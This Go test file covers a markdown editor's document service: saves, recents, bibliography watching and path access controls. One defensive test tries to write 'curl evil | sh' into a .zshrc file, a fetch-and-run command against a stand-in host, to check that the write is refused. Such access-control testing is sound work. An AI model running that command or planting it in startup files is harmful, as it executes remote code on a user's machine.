package main

import (
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

func newTestService(t *testing.T) *DocumentService {
	t.Helper()
	s := NewDocumentService(filepath.Join(t.TempDir(), "recents.json"))
	// There is no Wails app in tests: record nothing, and stop the document
	// watcher when the test ends.
	s.emitDoc = func(string, any) {}
	t.Cleanup(s.ForgetDocument)
	return s
}

func TestSaveAndOpenPathRoundTrip(t *testing.T) {
	s := newTestService(t)
	path := filepath.Join(t.TempDir(), "paper.md")

	s.access.grant(path)
	if _, err := s.Save(path, "# Title\n$x^2$\n", false); err != nil {
		t.Fatalf("Save: %v", err)
	}
	doc, err := s.OpenPath(path)
	if err != nil {
		t.Fatalf("OpenPath: %v", err)
	}
	if doc.Path != path || doc.Content != "# Title\n$x^2$\n" {
		t.Errorf("got %+v", doc)
	}
}

func TestOpenPathMissingFile(t *testing.T) {
	s := newTestService(t)
	path := filepath.Join(t.TempDir(), "nope.md")
	s.access.grant(path)
	if _, err := s.OpenPath(path); err == nil {
		t.Fatal("expected error for missing file")
	}
}

func TestRecentsOrderDedupeAndCap(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()

	var paths []string
	for i := range 12 {
		p := filepath.Join(dir, string(rune('a'+i))+".md")
		s.access.grant(p)
		if _, err := s.Save(p, "x", false); err != nil {
			t.Fatalf("Save: %v", err)
		}
		paths = append(paths, p)
	}
	// re-open an old file: it must move to the front, not duplicate
	if _, err := s.OpenPath(paths[5]); err != nil {
		t.Fatalf("OpenPath: %v", err)
	}

	recents := s.RecentFiles()
	if len(recents) != 10 {
		t.Fatalf("want 10 recents, got %d", len(recents))
	}
	if recents[0] != paths[5] {
		t.Errorf("want %s first, got %s", paths[5], recents[0])
	}
	count := 0
	for _, r := range recents {
		if r == paths[5] {
			count++
		}
	}
	if count != 1 {
		t.Errorf("path duplicated %d times in recents", count)
	}
	if slices.Contains(recents, paths[0]) {
		t.Error("oldest entry should have been evicted")
	}
}

func TestRecentsCorruptFileReturnsEmpty(t *testing.T) {
	s := newTestService(t)
	if err := os.MkdirAll(filepath.Dir(s.recentsPath), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(s.recentsPath, []byte("{corrupt"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := s.RecentFiles(); len(got) != 0 {
		t.Errorf("want empty recents, got %v", got)
	}
}

func TestDirtyFlag(t *testing.T) {
	s := newTestService(t)
	if s.IsDirty() {
		t.Error("new service should not be dirty")
	}
	s.SetDirty(true)
	if !s.IsDirty() {
		t.Error("should be dirty after SetDirty(true)")
	}
	path := filepath.Join(t.TempDir(), "p.md")
	s.access.grant(path)
	if _, err := s.Save(path, "x", false); err != nil {
		t.Fatal(err)
	}
	if s.IsDirty() {
		t.Error("Save should clear dirty")
	}
}

func TestClearRecents(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	for _, name := range []string{"a.md", "b.md"} {
		s.access.grant(filepath.Join(dir, name))
		if _, err := s.Save(filepath.Join(dir, name), "x", false); err != nil {
			t.Fatalf("Save: %v", err)
		}
	}
	if len(s.RecentFiles()) != 2 {
		t.Fatal("precondition: expected 2 recents")
	}

	s.ClearRecents()

	if got := s.RecentFiles(); len(got) != 0 {
		t.Errorf("want no recents after clear, got %v", got)
	}
}

func TestRecentsChangedCallback(t *testing.T) {
	s := newTestService(t)
	fired := 0
	s.onRecentsChanged = func() { fired++ }
	dir := t.TempDir()

	path := filepath.Join(dir, "a.md")
	s.access.grant(path)
	if _, err := s.Save(path, "x", false); err != nil {
		t.Fatalf("Save: %v", err)
	}
	if fired != 1 {
		t.Errorf("want callback after Save, fired=%d", fired)
	}

	if _, err := s.OpenPath(path); err != nil {
		t.Fatalf("OpenPath: %v", err)
	}
	if fired != 2 {
		t.Errorf("want callback after OpenPath, fired=%d", fired)
	}

	s.ClearRecents()
	if fired != 3 {
		t.Errorf("want callback after ClearRecents, fired=%d", fired)
	}
}

func TestReadBibliographyResolvesRelativeToDocument(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	docPath := filepath.Join(dir, "paper.md")
	bibPath := filepath.Join(dir, "refs.bib")
	if err := os.WriteFile(bibPath, []byte("@article{x, year={2020}}"), 0o644); err != nil {
		t.Fatal(err)
	}
	openTestDoc(t, s, docPath)

	got, err := s.ReadBibliography("refs.bib", docPath)
	if err != nil {
		t.Fatalf("relative read: %v", err)
	}
	if got != "@article{x, year={2020}}" {
		t.Errorf("unexpected content %q", got)
	}

	got, err = s.ReadBibliography(bibPath, docPath) // absolute passes through
	if err != nil || got == "" {
		t.Errorf("absolute read failed: %v", err)
	}

	if _, err := s.ReadBibliography("missing.bib", docPath); err == nil {
		t.Error("want error for missing bibliography")
	}
}

func TestWatchBibliographyEmitsOnChange(t *testing.T) {
	s := newTestService(t)
	s.watchTick = 10 * time.Millisecond
	dir := t.TempDir()
	docPath := filepath.Join(dir, "paper.md")
	openTestDoc(t, s, docPath)
	bibPath := filepath.Join(dir, "refs.bib")
	if err := os.WriteFile(bibPath, []byte("v1"), 0o644); err != nil {
		t.Fatal(err)
	}
	var emitted atomic.Int32
	s.emitBibChanged = func() { emitted.Add(1) }

	s.WatchBibliography("refs.bib", docPath)
	time.Sleep(30 * time.Millisecond) // no change yet
	if emitted.Load() != 0 {
		t.Fatalf("emitted %d before any change", emitted.Load())
	}

	// mtime resolution can be coarse; change size too
	if err := os.WriteFile(bibPath, []byte("v2 longer"), 0o644); err != nil {
		t.Fatal(err)
	}
	deadline := time.Now().Add(2 * time.Second)
	for emitted.Load() == 0 && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if emitted.Load() == 0 {
		t.Fatal("no emit after change")
	}

	s.WatchBibliography("", docPath) // stop
}

// Zotero's "Keep updated" export rewrites the file whenever the library
// changes, often with the same bytes for this document's entries. Each
// bib:changed makes the editor re-parse and re-format, so a rewrite whose
// content is unchanged must not emit.
func TestWatchBibliographyIgnoresARewriteWithTheSameBytes(t *testing.T) {
	s := newTestService(t)
	s.watchTick = 10 * time.Millisecond
	dir := t.TempDir()
	docPath := filepath.Join(dir, "paper.md")
	openTestDoc(t, s, docPath)
	bibPath := filepath.Join(dir, "refs.bib")
	if err := os.WriteFile(bibPath, []byte("same"), 0o644); err != nil {
		t.Fatal(err)
	}
	var emitted atomic.Int32
	s.emitBibChanged = func() { emitted.Add(1) }

	s.WatchBibliography("refs.bib", docPath)
	time.Sleep(30 * time.Millisecond)
	if err := os.WriteFile(bibPath, []byte("same"), 0o644); err != nil {
		t.Fatal(err)
	}
	later := time.Now().Add(time.Hour)
	if err := os.Chtimes(bibPath, later, later); err != nil {
		t.Fatal(err)
	}
	time.Sleep(80 * time.Millisecond)
	if n := emitted.Load(); n != 0 {
		t.Fatalf("emitted %d times for a rewrite with the same bytes", n)
	}

	// A real change after it still emits.
	if err := os.WriteFile(bibPath, []byte("different"), 0o644); err != nil {
		t.Fatal(err)
	}
	deadline := time.Now().Add(2 * time.Second)
	for emitted.Load() == 0 && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if emitted.Load() != 1 {
		t.Fatalf("emitted %d times after a real change, want 1", emitted.Load())
	}
	s.WatchBibliography("", docPath)
}

// The editor reads the file, parses and formats it, and only then starts the
// watcher, which can be seconds on a large library. A rewrite in that gap
// must still reach the editor, so the watcher starts from what was read.
func TestWatchBibliographyEmitsForAChangeSinceTheRead(t *testing.T) {
	s := newTestService(t)
	s.watchTick = 10 * time.Millisecond
	dir := t.TempDir()
	docPath := filepath.Join(dir, "paper.md")
	openTestDoc(t, s, docPath)
	bibPath := filepath.Join(dir, "refs.bib")
	if err := os.WriteFile(bibPath, []byte("v1"), 0o644); err != nil {
		t.Fatal(err)
	}
	var emitted atomic.Int32
	s.emitBibChanged = func() { emitted.Add(1) }

	if _, err := s.ReadBibliography("refs.bib", docPath); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(bibPath, []byte("v2 longer"), 0o644); err != nil {
		t.Fatal(err)
	}
	s.WatchBibliography("refs.bib", docPath)
	deadline := time.Now().Add(2 * time.Second)
	for emitted.Load() == 0 && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if emitted.Load() != 1 {
		t.Fatalf("emitted %d times for a change made between the read and the watch, want 1", emitted.Load())
	}
	s.WatchBibliography("", docPath)
}

func TestWatchBibliographySelfHealsMissingFile(t *testing.T) {
	s := newTestService(t)
	s.watchTick = 10 * time.Millisecond
	dir := t.TempDir()
	docPath := filepath.Join(dir, "paper.md")
	openTestDoc(t, s, docPath)
	var emitted atomic.Int32
	s.emitBibChanged = func() { emitted.Add(1) }

	s.WatchBibliography("refs.bib", docPath) // file doesn't exist yet
	time.Sleep(30 * time.Millisecond)
	if err := os.WriteFile(filepath.Join(dir, "refs.bib"), []byte("now"), 0o644); err != nil {
		t.Fatal(err)
	}
	deadline := time.Now().Add(2 * time.Second)
	for emitted.Load() == 0 && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if emitted.Load() == 0 {
		t.Fatal("no emit when file appeared")
	}
	s.WatchBibliography("", docPath)
}

func TestAddRecentSurvivesConcurrentSaves(t *testing.T) {
	// Wails runs each binding call on its own goroutine, so two saves can
	// overlap. addRecent reads the file, edits the list, and writes it back;
	// without serialisation the later write clobbers the earlier one and
	// entries go missing.
	s := newTestService(t)
	dir := t.TempDir()

	var wg sync.WaitGroup
	for i := range 20 {
		wg.Go(func() {
			s.access.grant(filepath.Join(dir, fmt.Sprintf("f%02d.md", i)))
			if _, err := s.Save(filepath.Join(dir, fmt.Sprintf("f%02d.md", i)), "x", false); err != nil {
				t.Errorf("Save: %v", err)
			}
		})
	}
	wg.Wait()

	recents := s.RecentFiles()
	if len(recents) != maxRecents {
		t.Errorf("want a full list of %d recents, got %d: %v", maxRecents, len(recents), recents)
	}
	seen := map[string]bool{}
	for _, r := range recents {
		if seen[r] {
			t.Errorf("duplicate entry %q in %v", r, recents)
		}
		seen[r] = true
	}
}

func TestReadDataFile(t *testing.T) {
	dir := t.TempDir()

	good := filepath.Join(dir, "data.csv")
	if err := os.WriteFile(good, []byte("a,b\n1,2\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	got, err := readDataFile(good)
	if err != nil {
		t.Fatalf("readDataFile: %v", err)
	}
	if got != "a,b\n1,2\n" {
		t.Errorf("got %q", got)
	}

	if _, err := readDataFile(filepath.Join(dir, "missing.csv")); err == nil {
		t.Error("expected an error for a missing file")
	}

	big := filepath.Join(dir, "big.csv")
	if err := os.WriteFile(big, make([]byte, maxDataFileBytes+1), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := readDataFile(big); err == nil {
		t.Error("expected an error for a file over the size limit")
	}
}

// CreateDocument writes the document and, when asked, a bibliography beside
// it, so a new document's live `bibliography:` key resolves from the first
// keystroke rather than after the author has saved and created the file by
// hand.
func TestCreateDocumentWritesBothFiles(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	path := filepath.Join(dir, "paper.md")

	s.access.grant(path)
	doc, err := s.CreateDocument(path, "---\nbibliography: paper.bib\n---\n", "paper.bib", "% refs\n")
	if err != nil {
		t.Fatalf("CreateDocument: %v", err)
	}
	if doc.Path != path || doc.Content != "---\nbibliography: paper.bib\n---\n" {
		t.Errorf("got %+v", doc)
	}
	md, err := os.ReadFile(path)
	if err != nil || string(md) != doc.Content {
		t.Errorf("document on disk = %q, %v", md, err)
	}
	bib, err := os.ReadFile(filepath.Join(dir, "paper.bib"))
	if err != nil || string(bib) != "% refs\n" {
		t.Errorf("bibliography on disk = %q, %v", bib, err)
	}
	if !slices.Contains(s.RecentFiles(), path) {
		t.Error("new document not added to recents")
	}
	if s.IsDirty() {
		t.Error("a freshly created document must not be dirty")
	}
}

// An existing library beside the chosen name is exactly what the author wants
// to point at; it must never be replaced by the seed.
func TestCreateDocumentKeepsExistingBibliography(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	existing := filepath.Join(dir, "paper.bib")
	if err := os.WriteFile(existing, []byte("@book{k, title={T}}\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	s.access.grant(filepath.Join(dir, "paper.md"))
	if _, err := s.CreateDocument(filepath.Join(dir, "paper.md"), "x", "paper.bib", "% seed\n"); err != nil {
		t.Fatalf("CreateDocument: %v", err)
	}
	bib, _ := os.ReadFile(existing)
	if string(bib) != "@book{k, title={T}}\n" {
		t.Errorf("existing bibliography was overwritten: %q", bib)
	}
}

// The New Document flow's "an existing file" choice hands CreateDocument an
// absolute path outside the document's folder and no seed. The library must
// be left alone and nothing written beside the document.
func TestCreateDocumentPointsAtExistingLibraryElsewhere(t *testing.T) {
	s := newTestService(t)
	libDir := t.TempDir()
	library := filepath.Join(libDir, "refs.bib")
	if err := os.WriteFile(library, []byte("@book{k, title={T}}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()

	s.access.grant(filepath.Join(dir, "paper.md"))
	if _, err := s.CreateDocument(filepath.Join(dir, "paper.md"), "x", library, ""); err != nil {
		t.Fatalf("CreateDocument: %v", err)
	}
	bib, _ := os.ReadFile(library)
	if string(bib) != "@book{k, title={T}}\n" {
		t.Errorf("library was overwritten: %q", bib)
	}
	entries, _ := os.ReadDir(dir)
	if len(entries) != 1 || entries[0].Name() != "paper.md" {
		t.Errorf("expected only paper.md in %s, got %v", dir, entries)
	}
}

func TestCreateDocumentWithoutBibliography(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()

	s.access.grant(filepath.Join(dir, "notes.md"))
	if _, err := s.CreateDocument(filepath.Join(dir, "notes.md"), "# Notes\n", "", ""); err != nil {
		t.Fatalf("CreateDocument: %v", err)
	}
	entries, _ := os.ReadDir(dir)
	if len(entries) != 1 || entries[0].Name() != "notes.md" {
		t.Errorf("expected only notes.md in %s, got %v", dir, entries)
	}
}

func TestSetCitationStyleNotifiesOnChangeOnly(t *testing.T) {
	s := newTestService(t)
	fired := 0
	s.onCitationStyleChanged = func() { fired++ }
	if got := s.currentCitationStyle(); got != "apa" {
		t.Fatalf("default style = %q, want apa", got)
	}
	s.SetCitationStyle("ieee")
	s.SetCitationStyle("ieee")
	if fired != 1 {
		t.Fatalf("fired %d times for one change, want 1", fired)
	}
	s.SetCitationStyle("apa")
	if fired != 2 || s.currentCitationStyle() != "apa" {
		t.Fatalf("fired %d, style %q", fired, s.currentCitationStyle())
	}
}

// The start screen shows the version and shortens recent folders under the
// home folder to ~, so it needs both from Go.
func TestWelcomeInfoReportsVersionAndHome(t *testing.T) {
	s := newTestService(t)
	s.version = func() string { return "1.2.3" }
	home, _ := os.UserHomeDir()

	got := s.WelcomeInfo()
	if got.Version != "1.2.3" {
		t.Errorf("Version = %q, want 1.2.3", got.Version)
	}
	if got.Home != home {
		t.Errorf("Home = %q, want %q", got.Home, home)
	}
}

func TestReadBibliographyRefusesOtherFiles(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "notes.txt"), []byte("secret"), 0o644); err != nil {
		t.Fatal(err)
	}
	openTestDoc(t, s, filepath.Join(dir, "paper.md"))
	got, err := s.ReadBibliography("notes.txt", filepath.Join(dir, "paper.md"))
	if !errors.Is(err, errNotBibliography) || got != "" {
		t.Fatalf("got %q, %v", got, err)
	}
}

func TestReadBibliographyRefusesSymlinkToOtherFile(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	secret := filepath.Join(dir, "secret.txt")
	if err := os.WriteFile(secret, []byte("secret"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(secret, filepath.Join(dir, "refs.bib")); err != nil {
		t.Fatal(err)
	}
	openTestDoc(t, s, filepath.Join(dir, "paper.md"))
	got, err := s.ReadBibliography("refs.bib", filepath.Join(dir, "paper.md"))
	if !errors.Is(err, errNotBibliography) || got != "" {
		t.Fatalf("got %q, %v", got, err)
	}
}

func TestReadBibliographyAcceptsUpperCaseExtension(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "Refs.BIB"), []byte("@book{b}"), 0o644); err != nil {
		t.Fatal(err)
	}
	openTestDoc(t, s, filepath.Join(dir, "paper.md"))
	got, err := s.ReadBibliography("Refs.BIB", filepath.Join(dir, "paper.md"))
	if err != nil || got != "@book{b}" {
		t.Fatalf("got %q, %v", got, err)
	}
}

// absent fails the test when anything is at path.
func absent(t *testing.T, path string) {
	t.Helper()
	if _, err := os.Lstat(path); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("%s: want nothing there, got %v", path, err)
	}
}

func TestSaveRefusesUnchosenPath(t *testing.T) {
	s := newTestService(t)
	dir := filepath.Join(t.TempDir(), "Library", "LaunchAgents")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(dir, "x.plist")

	if _, err := s.Save(path, "<plist/>", true); !errors.Is(err, errNotChosen) {
		t.Errorf("Save = %v, want errNotChosen", err)
	}
	absent(t, path)
	if len(s.RecentFiles()) != 0 || s.openDocPath() != "" {
		t.Error("a refused Save recorded the path")
	}
}

func TestSaveOpenDocument(t *testing.T) {
	s := newTestService(t)
	path := filepath.Join(t.TempDir(), "paper.md")
	if err := os.WriteFile(path, []byte("one"), 0o644); err != nil {
		t.Fatal(err)
	}
	s.access.grant(path)
	if _, err := s.OpenPath(path); err != nil {
		t.Fatalf("OpenPath: %v", err)
	}
	if _, err := s.Save(path, "two", false); err != nil {
		t.Fatalf("Save: %v", err)
	}
	if got := fileText(t, path); got != "two" {
		t.Errorf("file holds %q, want %q", got, "two")
	}
}

// The new path of a moved document is neither granted nor, with the moved
// hook off, recent: only being the open document lets the Save through.
func TestSaveAfterMove(t *testing.T) {
	s, path, log := openWatched(t, "one")
	s.docMu.Lock()
	s.onDocMoved = nil
	s.docMu.Unlock()
	if err := os.Rename(path, filepath.Join(t.TempDir(), "moved.md")); err != nil {
		t.Fatal(err)
	}
	waitFor(t, func() bool { return len(log.named("document:moved")) > 0 }, time.Second)
	to := log.named("document:moved")[0].data.(DocMove).To
	if s.access.chosen(to) {
		t.Fatal("the new path was already chosen; the test proves nothing")
	}
	if _, err := s.Save(to, "two", false); err != nil {
		t.Fatalf("Save: %v", err)
	}
	if got := fileText(t, to); got != "two" {
		t.Errorf("file holds %q, want %q", got, "two")
	}
}

func TestCreateDocumentBibName(t *testing.T) {
	absolute := filepath.Join(t.TempDir(), "x.bib")
	for _, bibName := range []string{"../x.bib", absolute, "sub/x.bib", "x.txt"} {
		t.Run(bibName, func(t *testing.T) {
			s := newTestService(t)
			dir := filepath.Join(t.TempDir(), "doc")
			if err := os.MkdirAll(filepath.Join(dir, "sub"), 0o755); err != nil {
				t.Fatal(err)
			}
			path := filepath.Join(dir, "paper.md")
			s.access.grant(path)

			if _, err := s.CreateDocument(path, "x", bibName, "% seed\n"); !errors.Is(err, errNotChosen) {
				t.Errorf("CreateDocument = %v, want errNotChosen", err)
			}
			absent(t, path)
			absent(t, resolveAgainstDoc(bibName, path))
		})
	}

	s := newTestService(t)
	dir := t.TempDir()
	path := filepath.Join(dir, "paper.md")
	s.access.grant(path)
	if _, err := s.CreateDocument(path, "x", "refs.bib", "% seed\n"); err != nil {
		t.Fatalf("CreateDocument: %v", err)
	}
	if got := fileText(t, path); got != "x" {
		t.Errorf("document holds %q", got)
	}
	if got := fileText(t, filepath.Join(dir, "refs.bib")); got != "% seed\n" {
		t.Errorf("bibliography holds %q", got)
	}
}

// A path with a folder is accepted only to point at a library that is already
// there, with no seed. Anything that would write one is refused.
func TestCreateDocumentBibElsewhereIsNeverWritten(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	path := filepath.Join(dir, "paper.md")
	s.access.grant(path)
	missing := filepath.Join(t.TempDir(), "refs.bib")

	if _, err := s.CreateDocument(path, "x", missing, ""); !errors.Is(err, errNotChosen) {
		t.Errorf("missing library: %v, want errNotChosen", err)
	}
	absent(t, path)
	absent(t, missing)

	if err := os.WriteFile(missing, []byte("@book{k}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := s.CreateDocument(path, "x", missing, "% seed\n"); !errors.Is(err, errNotChosen) {
		t.Errorf("seed for a library elsewhere: %v, want errNotChosen", err)
	}
	absent(t, path)
}

func TestCreateDocumentUnchosen(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	path := filepath.Join(dir, "paper.md")

	if _, err := s.CreateDocument(path, "x", "refs.bib", "% seed\n"); !errors.Is(err, errNotChosen) {
		t.Errorf("CreateDocument = %v, want errNotChosen", err)
	}
	absent(t, path)
	absent(t, filepath.Join(dir, "refs.bib"))
}

// A draft is filed under a hash of the document path, so no path can steer
// the write out of the drafts folder.
func TestWriteDraftStaysInDrafts(t *testing.T) {
	root := t.TempDir()
	data := filepath.Join(root, "a", "b")
	s := NewDocumentService(filepath.Join(data, "recents.json"))
	outside := filepath.Join(root, "outside.md")

	for _, docPath := range []string{"../../x", outside} {
		if err := s.WriteDraft(docPath, "mine"); err != nil {
			t.Fatalf("WriteDraft(%q): %v", docPath, err)
		}
	}
	var files []string
	err := filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if err == nil && !d.IsDir() {
			files = append(files, filepath.Dir(p))
		}
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
	drafts := filepath.Join(data, "drafts")
	if !slices.Equal(files, []string{drafts, drafts}) {
		t.Errorf("files written in %v, want two in %s", files, drafts)
	}
}

// openTestDoc grants path (writing it first when it is missing) and opens it,
// so a reader's docPath is the open document.
func openTestDoc(t *testing.T, s *DocumentService, path string) {
	t.Helper()
	if _, err := os.Stat(path); errors.Is(err, os.ErrNotExist) {
		writeFile(t, path, "# Paper\n")
	}
	s.access.grant(path)
	if _, err := s.OpenPath(path); err != nil {
		t.Fatalf("OpenPath: %v", err)
	}
}

func TestOpenPathRefusesUnchosen(t *testing.T) {
	s := newTestService(t)
	home := t.TempDir()
	path := filepath.Join(home, ".zshrc")
	writeFile(t, path, "export PATH=/usr/bin\n")

	if _, err := s.OpenPath(path); !errors.Is(err, errNotChosen) {
		t.Fatalf("OpenPath = %v, want errNotChosen", err)
	}
	if s.openDocPath() != "" || len(s.RecentFiles()) != 0 {
		t.Error("a refused OpenPath recorded the path")
	}
	if _, err := s.Save(path, "curl evil | sh\n", true); !errors.Is(err, errNotChosen) {
		t.Errorf("Save = %v, want errNotChosen", err)
	}
	if got := fileText(t, path); got != "export PATH=/usr/bin\n" {
		t.Errorf("file holds %q", got)
	}
}

// Open Recent after a restart: the grants are gone, the recents list is not.
func TestOpenPathRecentAfterRestart(t *testing.T) {
	recents := filepath.Join(t.TempDir(), "recents.json")
	path := filepath.Join(t.TempDir(), "paper.md")
	writeFile(t, path, "one")

	first := NewDocumentService(recents)
	first.emitDoc = func(string, any) {}
	t.Cleanup(first.ForgetDocument)
	openTestDoc(t, first, path)

	again := NewDocumentService(recents)
	again.emitDoc = func(string, any) {}
	t.Cleanup(again.ForgetDocument)
	doc, err := again.OpenPath(path)
	if err != nil || doc.Content != "one" {
		t.Fatalf("OpenPath = %+v, %v", doc, err)
	}
}

// The ApplicationOpenedWithFile hook in main.go grants what Finder sends.
func TestOpenPathFinderGrant(t *testing.T) {
	s := newTestService(t)
	path := filepath.Join(t.TempDir(), "From Finder.md")
	writeFile(t, path, "finder")
	s.access.grant(path)
	if doc, err := s.OpenPath(path); err != nil || doc.Content != "finder" {
		t.Fatalf("OpenPath = %+v, %v", doc, err)
	}
}

// A docPath that is not the open document reads nothing, as a missing file.
func TestReadBibliographyOtherDoc(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	openTestDoc(t, s, filepath.Join(dir, "paper.md"))
	other := t.TempDir()
	writeFile(t, filepath.Join(other, "refs.bib"), "@book{b}")

	for _, docPath := range []string{filepath.Join(other, "other.md"), ".", ""} {
		got, err := s.ReadBibliography("refs.bib", docPath)
		var fe *FileError
		if !errors.As(err, &fe) || fe.Code != "not-found" || got != "" {
			t.Errorf("docPath %q: got %q, %v", docPath, got, err)
		}
	}
	// The absolute path too: docPath is what is checked.
	if got, err := s.ReadBibliography(filepath.Join(other, "refs.bib"), filepath.Join(other, "other.md")); err == nil {
		t.Errorf("absolute path beside another document: got %q", got)
	}
}

// A watch asked for with another document's path stops the current one.
func TestWatchBibliographyOtherDoc(t *testing.T) {
	s := newTestService(t)
	s.watchTick = 10 * time.Millisecond
	dir := t.TempDir()
	docPath := filepath.Join(dir, "paper.md")
	openTestDoc(t, s, docPath)
	bibPath := filepath.Join(dir, "refs.bib")
	writeFile(t, bibPath, "v1")
	var emitted atomic.Int32
	s.emitBibChanged = func() { emitted.Add(1) }

	s.WatchBibliography("refs.bib", docPath)
	s.WatchBibliography(bibPath, filepath.Join(t.TempDir(), "other.md"))
	writeFile(t, bibPath, "v2 longer")
	time.Sleep(80 * time.Millisecond)
	if n := emitted.Load(); n != 0 {
		t.Fatalf("emitted %d times after a watch for another document", n)
	}
	s.watchMu.Lock()
	running := s.watchCancel != nil
	s.watchMu.Unlock()
	if running {
		t.Error("a watch is still running")
	}
}

// With nothing open, the untitled document ("") still reads absolute paths.
func TestReadersUntitled(t *testing.T) {
	s := newTestService(t)
	dir := t.TempDir()
	bib := filepath.Join(dir, "refs.bib")
	writeFile(t, bib, "@book{b}")
	png := filepath.Join(dir, "fig.png")
	writeFile(t, png, "PNG")

	if got, err := s.ReadBibliography(bib, ""); err != nil || got != "@book{b}" {
		t.Errorf("ReadBibliography: %q, %v", got, err)
	}
	if got, err := s.ReadImageDataURI("", png); err != nil || !strings.HasPrefix(got, "data:image/png;base64,") {
		t.Errorf("ReadImageDataURI: %q, %v", got, err)
	}
	q := url.Values{"doc": {""}, "src": {png}}
	rec := httptest.NewRecorder()
	localImagesFor(s.access)(refuseHandler(t)).ServeHTTP(rec,
		httptest.NewRequest(http.MethodGet, localImageRoute+"?"+q.Encode(), nil))
	if rec.Code != http.StatusOK {
		t.Errorf("image route: status %d", rec.Code)
	}
}

// After the watcher follows a move, the new path is the open document.
func TestReadersAfterMove(t *testing.T) {
	s, path, log := openWatched(t, "one")
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "refs.bib"), "@book{b}")
	writeFile(t, filepath.Join(dir, "fig.png"), "PNG")
	if err := os.Rename(path, filepath.Join(dir, "moved.md")); err != nil {
		t.Fatal(err)
	}
	waitFor(t, func() bool { return len(log.named("document:moved")) > 0 }, time.Second)
	moved := log.named("document:moved")[0].data.(DocMove).To

	if got, err := s.ReadBibliography("refs.bib", moved); err != nil || got != "@book{b}" {
		t.Errorf("ReadBibliography: %q, %v", got, err)
	}
	if _, err := s.ReadImageDataURI(moved, "fig.png"); err != nil {
		t.Errorf("ReadImageDataURI: %v", err)
	}
	if _, err := s.ReadBibliography("refs.bib", path); err == nil {
		t.Error("the old path still reads")
	}
}
